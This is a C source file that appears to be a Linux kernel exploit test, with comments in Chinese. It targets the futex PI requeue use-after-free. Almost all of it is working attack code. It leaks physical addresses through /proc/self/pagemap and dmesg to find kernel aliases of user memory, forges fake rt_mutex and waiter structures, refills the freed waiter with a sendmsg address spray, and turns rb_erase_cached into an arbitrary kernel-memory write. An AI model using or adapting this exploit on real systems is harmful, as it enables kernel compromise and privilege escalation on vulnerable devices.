/* uaf16_test.c — 用 rb_erase_cached 的 parent->rb_right 写实现任意地址写指针值 */
#define _GNU_SOURCE
#include <stdio.h>
#include <string.h>
#include <unistd.h>
#include <errno.h>
#include <stdint.h>
#include <stdlib.h>
#include <pthread.h>
#include <fcntl.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <sys/socket.h>
#include <sys/un.h>
#include <sys/uio.h>
#include <linux/futex.h>
#include <time.h>

static volatile uint32_t *f_target,*f_wait,*f_chain,*f_hold;
static volatile int waiter_ready, owner_started, waiter_waiting, forge_now, fired;
static int sv[2];
static void *fake_lock, *fake_task;
static uint64_t alias_lock, alias_task, linear_base;
#define W_OFF 0x100

static long fop(volatile uint32_t *u,int op,uint32_t val,void*to,void*u2,uint32_t v3){
  return syscall(SYS_futex,u,op,val,to,u2,v3);
}
static uint64_t pagemap_pfn(void *p){
  int fd=open("/proc/self/pagemap",O_RDONLY); if(fd<0) return 0;
  uint64_t e=0; off_t off=((uintptr_t)p/4096)*8;
  if(pread(fd,&e,8,off)!=8){ close(fd); return 0; }
  close(fd);
  if(!(e & (1ULL<<63))) return 0;
  return e & ((1ULL<<55)-1);
}
static uint64_t read_linear_base(void){
  FILE *f=popen("dmesg | grep -a '    memory  :' | head -1","r");
  if(!f) return 0;
  char line[256]; uint64_t v=0;
  if(fgets(line,sizeof line,f)){ char *p=strstr(line,"0x"); if(p) v=strtoull(p,NULL,16); }
  pclose(f); return v;
}
static uint64_t alias_of(void *p){
  uint64_t pfn=pagemap_pfn(p); if(!pfn) return 0;
  return linear_base + ((pfn<<12) - 0x40000000ULL);
}

static void *waiter_thread(void *x){
  (void)x;
  fop(f_chain,FUTEX_LOCK_PI,0,NULL,NULL,0);
  waiter_ready=1;
  while(!owner_started) usleep(1000);
  struct timespec ts; clock_gettime(CLOCK_MONOTONIC,&ts); ts.tv_sec+=1;
  waiter_waiting=1;
  long w=fop(f_wait,FUTEX_WAIT_REQUEUE_PI,0,&ts,(void*)f_target,0);
  printf("W: wait ret=%ld errno=%d\n",w,errno);
  long lh=fop(f_hold,FUTEX_LOCK_PI,0,NULL,NULL,0);
  printf("W: holds f_hold ret=%ld\n",lh);
  while(!forge_now){ for(volatile int i=0;i<20000;i++); }
  struct sockaddr_un sa; memset(&sa,0,sizeof sa); sa.sun_family=AF_UNIX;
  unsigned char *raw=(unsigned char*)&sa;
  *(uint64_t*)(raw+0x08)=0UL;
  *(uint64_t*)(raw+0x10)=alias_lock;
  *(uint32_t*)(raw+0x20)=120;             /* W->prio = task->prio → requeue=false */
  struct iovec iov; char b[8]="x"; iov.iov_base=b; iov.iov_len=1;
  struct msghdr m; memset(&m,0,sizeof m);
  m.msg_name=&sa; m.msg_namelen=sizeof sa; m.msg_iov=&iov; m.msg_iovlen=1;
  sendmsg(sv[0],&m,MSG_DONTWAIT);
  fired=1;
  for(;;){ for(volatile int i=0;i<20000;i++); if(fired>1) break; }
  return NULL;
}
static void *owner_thread(void *x){
  (void)x;
  fop(f_target,FUTEX_LOCK_PI,0,NULL,NULL,0);
  while(!waiter_ready) usleep(1000);
  owner_started=1;
  long lch=fop(f_chain,FUTEX_LOCK_PI,0,NULL,NULL,0);
  printf("O: chain ret=%ld\n",lch);
  return NULL;
}
static void *contender(void *x){
  (void)x;
  printf("C: trigger chain walk...\n"); fflush(stdout);
  long l=fop(f_hold,FUTEX_LOCK_PI,0,NULL,NULL,0);
  printf("C: ret=%ld errno=%d\n",l,errno);
  return NULL;
}

int main(void){
  if(socketpair(AF_UNIX,SOCK_DGRAM,0,sv)) return 1;
  fake_lock=mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_PRIVATE|MAP_ANONYMOUS,-1,0);
  fake_task=mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_PRIVATE|MAP_ANONYMOUS,-1,0);
  memset(fake_lock,0,4096); memset(fake_task,0,4096);
  *(volatile uint32_t*)((char*)fake_task+0x40)=0x41414141;
  *(volatile uint64_t*)((char*)fake_task+0x864)=0;
  *(volatile uint64_t*)((char*)fake_task+0x888)=0;  /* 先占位，后面按别名填 */
  linear_base=read_linear_base();
  alias_lock=alias_of(fake_lock);
  alias_task=alias_of(fake_task);
  if(!alias_lock||!alias_task){ printf("alias failed\n"); return 1; }
  /* fake lock */
  *(volatile uint64_t*)((char*)fake_lock+0x08)=alias_lock+W_OFF;   /* rb_node */
  *(volatile uint64_t*)((char*)fake_lock+0x10)=alias_lock+W_OFF;   /* rb_leftmost */
  *(volatile uint64_t*)((char*)fake_lock+0x18)=alias_task|1ULL;    /* owner */
  /* fake waiter: parent = (target-8), rb_right=0, rb_left = value to write */
  uint64_t target = alias_task + 0x40;          /* 目标：fake_task+0x40 */
  *(volatile uint64_t*)((char*)fake_lock+W_OFF+0x00)=(target-8)|1ULL;
  *(volatile uint64_t*)((char*)fake_lock+W_OFF+0x08)=0;
  *(volatile uint64_t*)((char*)fake_lock+W_OFF+0x10)=alias_lock;   /* 写入值（可写内核指针） */
  *(volatile uint64_t*)((char*)fake_lock+W_OFF+0x30)=0;
  *(volatile uint64_t*)((char*)fake_lock+W_OFF+0x38)=alias_lock;
  *(volatile uint32_t*)((char*)fake_lock+W_OFF+0x48)=0;
  printf("linear_base=0x%lx alias_lock=0x%lx alias_task=0x%lx target=0x%lx\n",
         (unsigned long)linear_base,(unsigned long)alias_lock,(unsigned long)alias_task,(unsigned long)target);
  printf("before: target mem = 0x%08x\n",(unsigned)*(volatile uint32_t*)((char*)fake_task+0x40));
  fflush(stdout);
  f_target=mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS,-1,0);
  f_wait  =mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS,-1,0);
  f_chain =mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS,-1,0);
  f_hold  =mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS,-1,0);
  *f_target=0;*f_wait=0;*f_chain=0;*f_hold=0;
  pthread_t tw,to,tc;
  pthread_create(&tw,NULL,waiter_thread,NULL);
  pthread_create(&to,NULL,owner_thread,NULL);
  while(!waiter_waiting||!owner_started) usleep(1000);
  usleep(100000);
  long r=fop(f_wait,FUTEX_CMP_REQUEUE_PI,1,(void*)1,(void*)f_target,0);
  printf("REQUEUE ret=%ld errno=%d\n",r,errno); fflush(stdout);
  sleep(2);
  forge_now=1;
  for(volatile int i=0;i<500000;i++);
  while(!fired){ for(volatile int i=0;i<10000;i++); }
  pthread_create(&tc,NULL,contender,NULL);
  sleep(2);
  printf("AFTER : target mem = 0x%016lx (expect 0x%lx)\n",
         (unsigned long)*(volatile uint64_t*)((char*)fake_task+0x40),(unsigned long)alias_lock);
  fflush(stdout);
  printf("done\n");
  return 0;
}
